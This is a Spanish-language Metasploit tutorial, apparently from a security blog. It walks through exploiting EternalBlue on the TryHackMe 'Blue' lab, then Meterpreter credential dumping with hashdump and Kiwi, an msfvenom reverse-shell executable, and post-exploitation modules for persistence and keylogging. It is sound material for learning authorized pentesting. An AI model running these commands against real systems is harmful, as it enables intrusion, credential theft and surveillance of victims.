## Introducción

Metasploit es uno de los frameworks más utilizados en el campo de la ciberseguridad, adoptado tanto por pentesters profesionales como por actores maliciosos. En esencia, Metasploit es una plataforma que permite a los usuarios entregar exploits contra un sistema objetivo aprovechando vulnerabilidades ya documentadas. El proceso es sencillo: identificar una vulnerabilidad existente, localizar el exploit diseñado para ella y enviarlo a la máquina objetivo.

Es importante entender que Metasploit no descubre nuevas vulnerabilidades por sí mismo. En cambio, automatiza la explotación de debilidades conocidas y ya documentadas, haciendo el proceso más rápido, estructurado y repetible. Esto es precisamente lo que lo convierte en una herramienta tan poderosa: cierra la brecha entre una vulnerabilidad publicada y una prueba de concepto en el mundo real.


##### **Usando Metasploit**

Metasploit viene preinstalado en sistemas operativos construidos específicamente para trabajo de ciberseguridad, como Kali Linux, Parrot OS y BlackArch. Estas distribuciones incluyen el framework por defecto, junto con muchas de las herramientas de soporte de las que depende, convirtiéndolas en el entorno recomendado para ejecutar Metasploit.

Sin embargo, la instalación no está limitada a distribuciones enfocadas en seguridad. Rapid7 proporciona instaladores oficiales de código abierto para Linux, Windows y macOS, y el instalador incluye todas las dependencias necesarias, incluyendo herramientas como Nmap y John the Ripper. Dicho esto, Windows generalmente no es la plataforma de elección para desplegar Metasploit, ya que muchas de las herramientas y utilidades de soporte no están disponibles en esa plataforma; se recomienda encarecidamente Linux.

Para quienes prefieran no usar un sistema operativo de seguridad dedicado, veamos cómo instalarlo manualmente.

```
# 1. Update and upgrade the system packages
sudo apt update && sudo apt upgrade -y

# 2. Install required dependencies
sudo apt install curl gpg gnupg2 postgresql libpq-dev zlib1g-dev \
build-essential libreadline-dev libssl-dev libyaml-dev \
libsqlite3-dev sqlite3 libpcap-dev libffi-dev git -y

# 3. Download and run the official Metasploit installer
curl https://raw.githubusercontent.com/rapid7/metasploit-omnibus/master/config/templates/metasploit-framework-wrappers/msfupdate.erb > msfinstall \
&& chmod 755 msfinstall \
&& sudo ./msfinstall

# 4. Start and enable PostgreSQL (Metasploit's database)
sudo systemctl start postgresql
sudo systemctl enable postgresql

# 5. Initialize the Metasploit database
msfdb init

# 6. Launch Metasploit
msfconsole
```


Una vez completada la instalación, es necesario agregar Metasploit al PATH del sistema para que comandos como `msfconsole` puedan ejecutarse desde cualquier ventana de terminal sin especificar la ruta completa cada vez.


```bash
# Add Metasploit to the system PATH
echo 'export PATH=/opt/metasploit-framework/bin:$PATH' >> ~/.bashrc

# Apply the changes to the current session
source ~/.bashrc

# Verify the installation was successful
msfconsole --version
```

> **Nota:** Este paso suele pasarse por alto pero es esencial; sin él, el sistema no reconocerá los comandos de Metasploit a menos que ya te encuentres dentro del directorio de instalación.

Una vez dentro de `msfconsole`, se recomienda verificar si Metasploit tiene una conexión activa a la base de datos. Esto se puede hacer con el siguiente comando:

```bash
db_status
```

<img src="/budahacksecurity/uploads/md_images/meta/msf.png" style="max-width:100%; border-radius:8px;">


Si la base de datos está conectada, Metasploit podrá almacenar resultados de escaneos, hosts descubiertos, credenciales y datos de sesión para su uso posterior. Si no hay conexión, el framework seguirá funcionando con normalidad; todos los módulos y exploits permanecen completamente funcionales, sin embargo, no se guardará nada en la base de datos y todos los datos se perderán al cerrar la sesión.

> **Nota:** Con fines de demostración, utilizamos la máquina **Blue** disponible en la plataforma TryHackMe. Esta es una sala orientada a Windows para principiantes, diseñada específicamente para practicar la explotación de la vulnerabilidad EternalBlue (MS17-010), lo que la convierte en un entorno controlado ideal para aplicar los conceptos cubiertos en esta documentación.


## **Navegando Metasploit**

#### **Búsqueda (Search)**

La biblioteca de módulos de Metasploit es extensa, y buscar con una sola palabra clave a menudo devolverá una cantidad abrumadora de resultados. Para acotar la búsqueda y encontrar un exploit específico de manera eficiente, se pueden combinar filtros en una sola consulta de búsqueda:

```bash
search eternalblue platform:windows type:exploit cve:2017 name:smb
```

<img src="/budahacksecurity/uploads/md_images/meta/msf1.png" style="max-width:100%; border-radius:8px;">
Los filtros de búsqueda disponibles incluyen:

| Filter      | Description                                |
| ----------- | ------------------------------------------ |
| `name:`     | Module name or keyword                     |
| `platform:` | Target platform (windows, linux, android…) |
| `type:`     | Module type (exploit, auxiliary, post…)    |
| `cve:`      | CVE year or full CVE ID                    |

#### **Escáneres (Scanners)**

Aunque no suelo depender con frecuencia de los escáneres integrados del Metasploit Framework en el día a día, han demostrado ser especialmente útiles durante escenarios de pivoting y movimiento lateral dentro de redes comprometidas.

Una de las ventajas clave del framework es su capacidad para gestionar automáticamente el enrutamiento de tráfico entre sesiones, eliminando en muchos casos la necesidad de configurar manualmente proxies SOCKS, túneles inversos o redirecciones de puertos locales. A través de módulos auxiliares y capacidades internas de enrutamiento, Metasploit simplifica considerablemente el acceso a segmentos de red internos durante compromisos de pentesting autorizados.

También es importante abordar un concepto erróneo bastante común: Metasploit no es únicamente una herramienta de explotación. El framework integra múltiples capacidades que abarcan distintas fases de una auditoría de seguridad ofensiva:

- **Módulos Auxiliares:** utilizados para tareas de reconocimiento y enumeración, como escaneo de puertos, identificación de versiones de servicios, fingerprinting y verificación de vulnerabilidades, sin necesidad de ejecutar un exploit directamente.
- **Generación de Payloads:** mediante herramientas como `msfvenom`, es posible crear payloads staged y stageless, ejecutables personalizados y mecanismos de acceso remoto para su uso en entornos de laboratorio controlados o escenarios de pruebas autorizadas.
- **Explotación de Vulnerabilidades:** la funcionalidad principal del framework, que permite la ejecución de exploits públicos contra servicios o sistemas vulnerables.
- **Post-Explotación y Pivoting:** capacidades avanzadas para escalación de privilegios, recolección de credenciales, movimiento lateral y acceso a redes internas a través de sesiones comprometidas.

Esta versatilidad establece a Metasploit como una plataforma integral de seguridad ofensiva y pentesting, mucho más allá de ser simplemente un lanzador de exploits.

**Escaneo de Puertos con Metasploit**

Para comenzar la fase de enumeración, usamos el módulo `auxiliary/scanner/portscan/syn` para identificar puertos abiertos en la máquina objetivo.

Primero, buscamos módulos de escaneo de puertos disponibles usando el siguiente comando:

```
search type:auxiliary name:TCP portscan
```

Esto devolvió cuatro módulos de escaneo:

```
#  Name                             Rank    Description
-  ----                             ----    -----------
0  auxiliary/scanner/portscan/xmas  normal  TCP "XMas" Port Scanner
1  auxiliary/scanner/portscan/ack   normal  TCP ACK Firewall Scanner
2  auxiliary/scanner/portscan/tcp   normal  TCP Port Scanner
3  auxiliary/scanner/portscan/syn   normal  TCP SYN Port Scanner
```

Un módulo puede cargarse de dos formas: por su número de índice o por su nombre completo:


```bash
use 2
# or
use auxiliary/scanner/portscan/tcp
```

Una vez cargado el módulo, inspeccionamos sus opciones configurables con `show options`:

```
Module options (auxiliary/scanner/portscan/tcp):

   Name         Current Setting  Required  Description
   ----         ---------------  --------  -----------
   CONCURRENCY  10               yes       The number of concurrent ports to check per host
   DELAY        0                yes       The delay between connections, per thread, in milliseconds
   JITTER       0                yes       The delay jitter factor (maximum value by which to +/- DELAY) in millisec
                                           onds.
   PORTS        1-1000           yes       Ports to scan (e.g. 22-25,80,110-900)
   RHOSTS       10.64.187.158    yes       The target host(s), see https://docs.metasploit.com/docs/using-metasploit
                                           /basics/using-metasploit.html
   THREADS      5                yes       The number of concurrent threads (max one per host)
   TIMEOUT      1000             yes       The socket connect timeout in milliseconds
```

El parámetro más crítico aquí es `RHOSTS`, que define el objetivo. `PORTS` puede ajustarse para acotar o ampliar el rango de escaneo, y `THREADS` puede incrementarse para acelerar el proceso.


Para asignar valores a los campos requeridos del módulo, usamos el comando `set` seguido del nombre de la opción y su valor:

<img src="/budahacksecurity/uploads/md_images/meta/msf2.png" style="max-width:100%; border-radius:8px;">

> Alternativamente, el comando `setg` puede usarse para establecer un valor de forma global, de modo que persista en todos los módulos durante la sesión actual, evitando la necesidad de redefinirlo cada vez que se carga un nuevo módulo:

Después de ejecutar el escaneo SYN, identificamos tres puertos abiertos en la máquina objetivo. Para obtener más información sobre los servicios que corren en esos puertos, podemos usar el módulo de detección de versión SMB:

```
search type:auxiliary name:smb scanner
```

<img src="/budahacksecurity/uploads/md_images/meta/msf3.png" style="max-width:100%; border-radius:8px;">

Después de ejecutar el módulo `smb_version`, podemos observar que el objetivo corre **Windows 7 Professional SP1**, con una versión de SMB **2.1** y un hostname de **JON-PC**.

Con esta información ya tenemos suficiente contexto para avanzar con la explotación. Sin embargo, antes de lanzar cualquier exploit, es buena práctica confirmar si el objetivo es realmente vulnerable. Para esto usamos el módulo auxiliar `smb_ms17_010`:

```
use auxiliary/scanner/smb/smb_ms17_010
```

Este módulo verifica si el sistema objetivo es susceptible a la vulnerabilidad EternalBlue (MS17-010) sin ejecutar ningún exploit, dándonos una confirmación limpia antes de proceder.

<img src="/budahacksecurity/uploads/md_images/meta/msf4.png" style="max-width:100%; border-radius:8px;">

#### **Explotación**

Como se estableció anteriormente, los exploits son scripts, técnicas o recursos que aprovechan una vulnerabilidad conocida en un sistema objetivo. En Metasploit, la sintaxis para cargar y configurar un módulo exploit sigue la misma estructura que los módulos auxiliares; sin embargo, cada exploit es diferente en naturaleza, ya que apunta a una vulnerabilidad específica y requiere su propio conjunto de parámetros dependiendo del vector de ataque involucrado.

Buscar módulos exploit relacionados con EternalBlue devuelve los siguientes resultados:
```
search type:exploit name:smb cve:2017 eternalblue

Matching Modules
================

#   Name                                    Disclosure Date  Rank     Check  Description
-   ----                                    ---------------  ----     -----  -----------
0   exploit/windows/smb/ms17_010_eternalblue  2017-03-14    average  Yes    MS17-010 EternalBlue SMB Remote Windows Kernel Pool Corruption
10  exploit/windows/smb/ms17_010_psexec       2017-03-14    normal   Yes    MS17-010 EternalRomance/EternalSynergy/EternalChampion SMB Remote Windows Code Execution
19  exploit/windows/smb/smb_doublepulsar_rce  2017-04-14    great    Yes    SMB DOUBLEPULSAR Remote Code Execution
```

Antes de ejecutar el exploit, es necesario definir un payload: el código que se ejecutará en la máquina objetivo una vez que la vulnerabilidad haya sido explotada exitosamente. En este caso usamos:

```bash
set PAYLOAD windows/x64/meterpreter/reverse_tcp
```

El payload actúa como el puente de comunicación entre la máquina del atacante y el objetivo comprometido. En este caso, `reverse_tcp` indica a la máquina objetivo que inicie una conexión de vuelta al atacante, estableciendo una sesión interactiva de Meterpreter. Es importante seleccionar un payload que sea compatible tanto con la arquitectura del objetivo, en este caso `x64`, como con el exploit utilizado.

<img src="/budahacksecurity/uploads/md_images/meta/msf5.png" style="max-width:100%; border-radius:8px;">

<img src="/budahacksecurity/uploads/md_images/meta/msf6.png" style="max-width:100%; border-radius:8px;">

Para este laboratorio seleccionamos `exploit/windows/smb/ms17_010_eternalblue`, que apunta a la vulnerabilidad MS17-010 y soporta múltiples versiones de Windows, incluyendo Windows 7, Windows 8, Windows 10 y Windows Server 2008 R2, entre otras.

Después de configurar los parámetros requeridos y ejecutar el exploit, podemos observar que se ejecutó exitosamente y se obtuvo una shell en la máquina objetivo.

Si queremos mantener la sesión de Meterpreter activa en segundo plano sin cerrarla, simplemente ejecutamos el comando `background` y confirmamos con `yes`. La sesión permanecerá abierta y disponible para su uso posterior.

Para listar todas las sesiones activas usamos:

```
sessions -l
```

Para retomar una sesión específica por su ID:

```
sessions -i <ID>
```

<img src="/budahacksecurity/uploads/md_images/meta/msf7.png" style="max-width:100%; border-radius:8px;">


#### **Meterpreter**

Meterpreter es una shell avanzada desarrollada específicamente para Metasploit. Funciona como un payload extensible, lo que significa que puede cargar funcionalidad adicional dinámicamente para interactuar con una máquina objetivo durante compromisos de pruebas de seguridad autorizados.

En ciertos escenarios, puede emplear técnicas como inyección reflexiva de DLL y migración de procesos para mejorar la estabilidad y las capacidades de evasión, aunque esto no garantiza una estabilidad completa en todos los entornos, ni que permanecerá indetectado por soluciones de seguridad modernas.

Para una comprensión técnica más profunda de cómo funcionan internamente los payloads de Meterpreter staged y stageless, consulta la siguiente publicación oficial de Rapid7 [post_meterpreter](https://www.rapid7.com/blog/post/2015/03/25/stageless-meterpreter-payloads/).


para obtener más información sobre el uso de meterpreter usamos el comando `help`:

```
help

Core Commands
=============

    Command                   Description
    -------                   -----------
    ?                         Help menu
    background                Backgrounds the current session
    bg                        Alias for background
    bgkill                    Kills a background meterpreter script
    bglist                    Lists running background scripts
    bgrun                     Executes a meterpreter script as a background thread
    channel                   Displays information or control active channels
    close                     Closes a channel
    detach                    Detach the meterpreter session (for http/https)
    disable_unicode_encoding  Disables encoding of unicode strings
    enable_unicode_encoding   Enables encoding of unicode strings
    exit                      Terminate the meterpreter session
    get_timeouts              Get the current session timeout values
    guid                      Get the session GUID
    help                      Help menu
    info                      Displays information about a Post module
    irb                       Open an interactive Ruby shell on the current session
    load                      Load one or more meterpreter extensions
    machine_id                Get the MSF ID of the machine attached to the session
    migrate                   Migrate the server to another process
    pivot                     Manage pivot listeners
    pry                       Open the Pry debugger on the current session
    quit                      Terminate the meterpreter session
    read                      Reads data from a channel
    resource                  Run the commands stored in a file
    run                       Executes a meterpreter script or Post 
```

Una vez establecida la sesión de Meterpreter, podemos comenzar a enumerar información sobre la máquina comprometida. El comando `sysinfo` devuelve detalles básicos del sistema como el hostname, la versión del sistema operativo y la arquitectura:

```bash
sysinfo
```

Para identificar el contexto de usuario bajo el cual se está ejecutando Meterpreter, usamos `getuid`:

```bash
getuid
```

En este caso, la salida devuelve `NT AUTHORITY\SYSTEM`, lo cual indica que el exploit se ejecutó directamente con privilegios máximos, el nivel de permisos más alto disponible en un sistema Windows, sin requerir ningún paso adicional de escalación de privilegios.

El comando `hashdump` extrae los hashes de contraseñas almacenados en la base de datos SAM de Windows del sistema comprometido:

```bash
hashdump
```

La salida devuelve las cuentas de usuario junto con sus hashes NTLM, que posteriormente pueden usarse en ataques de cracking offline o técnicas pass-the-hash durante el movimiento lateral.

<img src="/budahacksecurity/uploads/md_images/meta/msf8.png" style="max-width:100%; border-radius:8px;">

Dentro de la sesión activa de Meterpreter, es posible migrar de un proceso a otro usando el comando `migrate` seguido del ID del proceso objetivo. Esto es útil para mejorar la estabilidad de la sesión y evitar la detección, ya que permanecer en el proceso originalmente explotado puede ser riesgoso si ese proceso se cierra.

```bash
migrate <PID>
```

<img src="/budahacksecurity/uploads/md_images/meta/msf9.png" style="max-width:100%; border-radius:8px;">

Además de `hashdump`, podemos cargar la extensión **Kiwi** para realizar una extracción más profunda de las credenciales del sistema directamente desde memoria:

```bash
load kiwi
creds_all
```

Kiwi, basado en Mimikatz, nos permite recuperar hashes NTLM, tickets Kerberos y, en ciertas configuraciones, credenciales en texto plano, proporcionando una visión más completa de las credenciales disponibles en el sistema comprometido.

<img src="/budahacksecurity/uploads/md_images/meta/msf10.png" style="max-width:100%; border-radius:8px;">

## **MSFVenom, Payloads y Encoders**

`msfvenom` es el sucesor de las antiguas herramientas de Metasploit MSFPayload y MSFEncode, combinando ambas funcionalidades en una sola utilidad independiente dentro del Metasploit Framework.

Antes de entender cómo funciona `msfvenom`, es importante primero entender los payloads y los encoders, ya que estos dos componentes fueron la base a partir de la cual se originó `msfvenom`.

Históricamente, Metasploit separaba la generación de payloads y la codificación en dos herramientas diferentes:

- **MSFPayload** — responsable de generar payloads que se ejecutarían tras una explotación exitosa.
- **MSFEncode** — usado para codificar payloads, principalmente para evitar caracteres problemáticos y adaptar los payloads a ciertas restricciones de entrega.

Con el tiempo, mantener ambas herramientas de forma independiente se volvió ineficiente. Como resultado, Metasploit fusionó su funcionalidad en una sola utilidad:


**Payloads**

Un payload es el código que se ejecuta en el sistema objetivo después de que el exploit aprovecha exitosamente una vulnerabilidad. El exploit en sí solo proporciona el punto de entrada; el payload determina qué acción ocurrirá una vez logrado el acceso.


Ejemplos de acciones realizadas por los payloads:

- Abrir shells interactivas
- Establecer sesiones remotas
- Ejecutar Meterpreter
- Realizar tareas de post-explotación

Desglose de un payload de ejemplo:

```
windows/x64/meterpreter/reverse_tcp
```

- `windows` → sistema operativo objetivo
- `x64` → arquitectura
- `meterpreter` → tipo de payload
- `reverse_tcp` → método de conexión

**Encoders**

Los encoders modifican la representación de un payload preservando su funcionalidad. Su propósito original **no** era la evasión de antivirus; esto es un error común. Los encoders fueron diseñados principalmente para:

- Evitar caracteres inválidos (`NULL`, saltos de línea, etc.)
- Adaptar payloads a las restricciones del exploit
- Preservar la compatibilidad de ejecución

Uno de los encoders más conocidos en Metasploit es `x86/shikata_ga_nai`, que aplica transformaciones polimórficas a las instrucciones del payload manteniendo el mismo comportamiento.

Sin embargo, la codificación por sí sola no garantiza evadir antivirus o soluciones EDR modernas, ya que las defensas modernas analizan el comportamiento en tiempo de ejecución, la ejecución en memoria, la actividad de red, la inyección de procesos y las llamadas a la API.

**MSFVenom — Sintaxis y Uso**

La sintaxis básica de `msfvenom` es la siguiente:

```bash
msfvenom -p <payload> -e <encoder> -f <format> LHOST=<ip> LPORT=<port>
```

|Flag|Description|
|---|---|
|`-p`|Payload to use|
|`-e`|Encoder to apply|
|`-f`|Output format (exe, elf, raw, ps1, etc.)|
|`-a`|Target architecture (x86, x64)|
|`--platform`|Target platform (windows, linux, android, etc.)|
|`LHOST`|Attacker's IP address|
|`LPORT`|Listening port|

Para listar todos los payloads, encoders, formatos, plataformas y arquitecturas disponibles:

```bash
msfvenom -l payloads
msfvenom -l encoders
msfvenom -l formats
```

**Creando una Reverse Shell con MSFVenom**

El siguiente comando genera un payload stageless de Meterpreter en formato ejecutable dirigido a un sistema Windows x64:
```
msfvenom -p windows/x64/meterpreter_reverse_https LHOST="192.168.0.4" LPORT=1234 -f exe > example.exe
```

<img src="/budahacksecurity/uploads/md_images/meta/msf15.png" style="max-width:100%; border-radius:8px;">

Para recibir la conexión entrante, usamos el módulo `multi/handler` en msfconsole, configurándolo con los mismos valores de payload, LHOST y LPORT usados durante la generación del payload.

<img src="/budahacksecurity/uploads/md_images/meta/msf16.png" style="max-width:100%; border-radius:8px;">

<img src="/budahacksecurity/uploads/md_images/meta/msf17.png" style="max-width:100%; border-radius:8px;">
Una vez que el payload se transfiere a la máquina Windows 10 y se ejecuta, se establece una sesión activa de Meterpreter. A partir de ahí, ejecutamos `getsystem` para intentar escalar privilegios a nivel SYSTEM, y usamos `screenshot` para capturar el estado actual de la pantalla del objetivo.

<img src="/budahacksecurity/uploads/md_images/meta/msf18.png" style="max-width:100%; border-radius:8px;">

<img src="/budahacksecurity/uploads/md_images/meta/msf19.png" style="max-width:100%; border-radius:8px;">

Es importante entender que `msfvenom` no está limitado a una sola plataforma. Puede generar payloads y aplicar encoders dirigidos a una amplia gama de sistemas operativos y arquitecturas, desde Windows y Linux hasta macOS, Android y otros, cubriendo tanto entornos de escritorio como móviles.

Sin embargo, dado que los payloads de Metasploit son ampliamente conocidos y están extensamente catalogados, soluciones de seguridad como antivirus, EDR, IDS e IPS los detectarán con frecuencia. Esto no significa que los payloads sean ineficaces; significa que en compromisos reales autorizados, típicamente se requieren pasos adicionales. Existen herramientas y técnicas enfocadas en la ofuscación y el empaquetado de payloads específicamente para reducir la superficie de detección, aunque cubrir eso está fuera del alcance de esta documentación.

## **Post-explotación**

Una vez que la vulnerabilidad ha sido explotada exitosamente y se establece una sesión activa de Meterpreter, procedemos a la fase de post-explotación. Esta fase se enfoca en recopilar información adicional sobre el sistema comprometido, mantener el acceso y entender el alcance completo de lo que se puede alcanzar desde el objetivo, todo dentro de los límites del compromiso autorizado.

Enumerando usuarios con sesión activa:
```
run post/windows/gather/enum_logged_on_users 
```

Devuelve una lista de usuarios que actualmente tienen sesión iniciada o que han estado activos recientemente en la máquina objetivo.

<img src="/budahacksecurity/uploads/md_images/meta/msf11.png" style="max-width:100%; border-radius:8px;">

Detectando entorno de máquina virtual:
```
run  post/windows/gather/checkvm
```

Identifica si el objetivo se está ejecutando dentro de una máquina virtual, útil para entender la naturaleza del entorno que se está probando.

<img src="/budahacksecurity/uploads/md_images/meta/msf12.png" style="max-width:100%; border-radius:8px;">

Enumerando aplicaciones instaladas:
```
run  post/windows/gather/enum_applications
```

Lista todas las aplicaciones instaladas en el sistema objetivo, lo cual puede revelar superficie de ataque adicional o versiones de software vulnerables.

<img src="/budahacksecurity/uploads/md_images/meta/msf13.png" style="max-width:100%; border-radius:8px;">

**Local Exploit Suggester**

El módulo `local_exploit_suggester` analiza automáticamente el sistema comprometido e identifica posibles vectores de escalación de privilegios locales según la versión del sistema operativo y la arquitectura del objetivo:

```
run post/multi/recon/local_exploit_suggester
```

<img src="/budahacksecurity/uploads/md_images/meta/msf14.png" style="max-width:100%; border-radius:8px;">

En este caso, el módulo ejecutó 253 verificaciones de exploits contra el objetivo, un sistema Windows 7 Service Pack 1 x64, y devolvió múltiples candidatos viables, incluyendo:

- `bypassuac_comhijack` / `bypassuac_eventvwr` — técnicas de bypass de UAC específicas para Windows 7 SP1
- `cve_2019_1458_wizardopium` — escalación de privilegios local vía Win32k
- `ms16_075_reflection_juicy` — suplantación de token vía reflexión NTLM
- `exploit/windows/persistence/bits` — persistencia mediante Background Intelligent Transfer Service

Esta salida ilustra cómo un solo sistema sin parchear puede exponer numerosas rutas de ataque más allá del punto de entrada inicial, reforzando la importancia de mantener los sistemas actualizados y correctamente reforzados (hardened).


**Capacidades Adicionales de Post-Explotación**

Más allá de la extracción de credenciales y la escalación de privilegios, Metasploit incluye módulos adicionales de post-explotación que demuestran el alcance completo del acceso que un atacante puede lograr en un sistema comprometido. Estas capacidades son relevantes de entender desde una perspectiva defensiva, ya que resaltan lo que un actor no autorizado podría hacer si un sistema queda sin parchear:

- **Persistencia** — mantener el acceso a través de reinicios mediante módulos como `exploit/windows/persistence/bits`
- **Keylogging** — capturar pulsaciones de teclado vía `keyscan_start` y `keyscan_dump`
- **Webcam y audio** — acceder a la cámara y el micrófono del objetivo si están disponibles

Estas capacidades subrayan por qué la aplicación oportuna de parches, la segmentación de red y las soluciones de detección en endpoints son componentes críticos de cualquier estrategia de seguridad.

### **Referencias**

- Rapid7. (2015). _Deep Dive Into Stageless Meterpreter Payloads_. Rapid7 Blog. [https://www.rapid7.com/blog/post/2015/03/25/stageless-meterpreter-payloads/](https://www.rapid7.com/blog/post/2015/03/25/stageless-meterpreter-payloads/)
- Rapid7. (2024). _Metasploit Framework Documentation_. [https://docs.metasploit.com/](https://docs.metasploit.com/)
- Rapid7. _Metasploit Framework — GitHub Repository_. [https://github.com/rapid7/metasploit-framework](https://github.com/rapid7/metasploit-framework)
- TryHackMe. _Blue — Room_. [https://tryhackme.com/room/blue](https://tryhackme.com/room/blue)
- Microsoft. (2017). _MS17-010 Security Bulletin — EternalBlue_. [https://docs.microsoft.com/en-us/security-updates/securitybulletins/2017/ms17-010](https://docs.microsoft.com/en-us/security-updates/securitybulletins/2017/ms17-010)

